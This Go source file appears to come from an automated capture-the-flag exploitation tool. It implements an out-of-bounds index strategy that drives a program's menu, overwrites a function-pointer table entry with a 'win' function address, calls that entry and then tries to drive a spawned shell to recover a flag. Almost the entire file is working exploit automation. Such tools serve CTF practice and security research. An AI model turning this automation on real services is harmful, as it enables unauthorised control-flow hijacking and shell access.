package solve

import (
	"context"
	"fmt"
	"regexp"
	"strconv"
	"strings"

	"github.com/MoriartyPuth/PwnProbes/internal/runner"
)

// Tier 2: the out-of-bounds-index (array/function-pointer-table) class — the HTB
// `last_call` shape. A menu keeps a table of entries and exposes two index-driven
// actions whose index is not bounds-checked: a *set* that writes an
// attacker-supplied value into table[index], and a *call* that invokes
// table[index] as a function pointer. Overwriting an entry with a win function
// and then calling that index redirects execution — a WRITE primitive composed
// into CONTROL, with no overflow and no leak.
//
// This first increment is the no-leak, non-PIE core: the win function has a fixed
// address, so the value written is a known constant. It drives the menu
// prompt-agnostically (like the heap strategy) but sends the overwrite value as a
// *number* — these allocators store an integer the program later treats as a
// pointer, not raw buffer bytes — trying both decimal and hex encodings. The
// leak-driven variant (OOB *read* to recover a base, then a rebased write — the
// full PIE/libc `last_call`) is the next increment; so are negative-index-only
// reaches that need a disclosed base.

// Prompt classifiers local to this strategy. They are deliberately separate from
// the heap strategy's classifyPrompt: here a "value"/"address" prompt wants a
// numeric pointer, not the raw bytes heap's roleData sends, so sharing the heap
// classifier would mis-drive one of the two.
var (
	oobValuePromptRe = regexp.MustCompile(`(?i)value|address|\baddr\b|pointer|\bptr\b|\bhex\b|func|handler|callback|what`)
	oobIndexPromptRe = regexp.MustCompile(`(?i)index|\bidx\b|slot|which|\bentry\b|position|\bno\b|number`)
)

type oobRole int

const (
	oobUnknown oobRole = iota
	oobIndex
	oobValue
)

// classifyOOBPrompt maps a freshly read sub-prompt to the field it asks for.
// Value is checked before index so "address" wins over a trailing "no". A menu
// reappearing (two or more numbered option lines) is reported unknown so the
// caller stops feeding the current action.
func classifyOOBPrompt(text string) oobRole {
	if len(menuLineRe.FindAllStringSubmatch(text, -1)) >= 2 {
		return oobUnknown
	}
	tail := lastPromptLine(text)
	switch {
	case oobValuePromptRe.MatchString(tail):
		return oobValue
	case oobIndexPromptRe.MatchString(tail):
		return oobIndex
	}
	return oobUnknown
}

// oobMenu maps the two actions the write->call chain needs.
type oobMenu struct {
	set, call int
}

// inferOOBMenu reads the menu banner and maps a set-by-index (writes a value into
// a table entry) and a call-by-index (invokes a table entry) action.
func inferOOBMenu(text string) (oobMenu, bool) {
	labels := map[int]string{}
	for _, m := range menuLineRe.FindAllStringSubmatch(text, -1) {
		if n, err := strconv.Atoi(m[1]); err == nil {
			labels[n] = strings.TrimSpace(m[2])
		}
	}
	m := oobMenu{
		set:  keywordOption(labels, "set", "store", "write", "edit", "register", "update", "modify", "assign", "put", "add", "save"),
		call: keywordOption(labels, "call", "invoke", "run", "trigger", "exec", "use", "go", "jump", "fire"),
	}
	return m, m.set >= 0 && m.call >= 0 && m.set != m.call
}

// oobIndexControlStrategy infers the menu and tries, for each candidate table
// index and win function, to overwrite the entry with the win address and then
// call that index. Non-PIE 64-bit only (the win address must be fixed); no leak.
func (s *solver) oobIndexControlStrategy(ctx context.Context) (bool, error) {
	bin := s.report.Binary
	if bin.Bits != 64 || bin.Protections["pie"].Status == "enabled" {
		return false, nil
	}
	wins := orderedWinFunctions(bin)
	if len(wins) == 0 {
		return false, nil
	}

	// Infer the menu once.
	conn, cleanup, err := s.open(ctx)
	if err != nil {
		return false, err
	}
	banner := string(conn.RecvUntilIdle(s.idle()))
	conn.Close()
	cleanup()
	menu, ok := inferOOBMenu(banner)
	if !ok {
		s.report.Limitations = append(s.report.Limitations, "no index-driven set/call table menu inferred; oob_index_control skipped")
		return false, nil
	}

	// In-bounds entries first, then small out-of-bounds indices that reach an
	// adjacent function pointer / GOT-style slot. Bounded so the strategy stays
	// within its attempt budget on an unresponsive target.
	indices := []int{0, 1, 2, 3, 4, 5, 6, 7, -1, -2, -3}
	attempts := 0
	for _, w := range wins {
		for _, idx := range indices {
			for _, hexVal := range []bool{false, true} {
				if err := ctx.Err(); err != nil {
					return false, err
				}
				if attempts >= maxChainAttempt {
					s.report.Limitations = append(s.report.Limitations, "oob_index_control: exhausted the attempt budget without a write+call that recovered the flag")
					return false, nil
				}
				attempts++
				done, err := s.oobWriteThenCall(ctx, menu, idx, w.addr, hexVal)
				if err != nil || done {
					return done, err
				}
			}
		}
	}
	return false, nil
}

// oobWriteThenCall is one composed attempt: set table[index] = win (step 1, the
// WRITE), then call index (step 2, CONTROL — the program invokes win). The value
// is sent as a number, decimal or hex per hexVal.
func (s *solver) oobWriteThenCall(ctx context.Context, m oobMenu, index int, win uint64, hexVal bool) (bool, error) {
	conn, cleanup, err := s.open(ctx)
	if err != nil {
		return false, err
	}
	defer cleanup()
	defer conn.Close()

	var tr strings.Builder
	value := strconv.FormatUint(win, 10)
	if hexVal {
		value = fmt.Sprintf("%#x", win)
	}

	// drive sends a menu choice and answers up to a few index/value sub-prompts by
	// role. wantValue is whether this action writes a value (set) or only an index
	// (call).
	drive := func(choice int, wantValue bool) {
		tr.WriteString(string(conn.RecvUntilIdle(s.idle()))) // prompt/menu before the choice
		_ = conn.Send([]byte(strconv.Itoa(choice) + "\n"))
		sentIndex := false
		for f := 0; f < 4; f++ {
			p := string(conn.RecvUntilIdle(s.idle()))
			tr.WriteString(p)
			switch classifyOOBPrompt(p) {
			case oobIndex:
				_ = conn.Send([]byte(strconv.Itoa(index) + "\n"))
				sentIndex = true
				if !wantValue {
					return // call: the index is the only field; invocation follows
				}
			case oobValue:
				_ = conn.Send([]byte(value + "\n"))
				return // value is the terminal field of a set
			default:
				// No further recognizable prompt. If this is a call and we have
				// already supplied the index, the action is complete.
				if !wantValue && sentIndex {
					return
				}
				return
			}
		}
	}

	drive(m.set, true)   // table[index] = win
	drive(m.call, false) // call table[index] == win
	tr.WriteString(string(conn.RecvUntilIdle(s.idle())))
	_ = conn.Send([]byte(driveShell)) // in case win spawns a shell
	tr.WriteString(string(conn.RecvUntilIdle(s.idle())))

	out := tr.String()
	cands := s.ex.Find(out, []byte("oob-index-marker"), "session")
	note := fmt.Sprintf("oob index write->call: table[%d]=%#x (%s), then call", index, win, valueEnc(hexVal))
	return s.finalize("oob_index_control", note, []byte(value), runner.Result{Outcome: "session", ExitCode: -1, Stdout: out}, cands), nil
}

func valueEnc(hexVal bool) string {
	if hexVal {
		return "hex"
	}
	return "decimal"
}
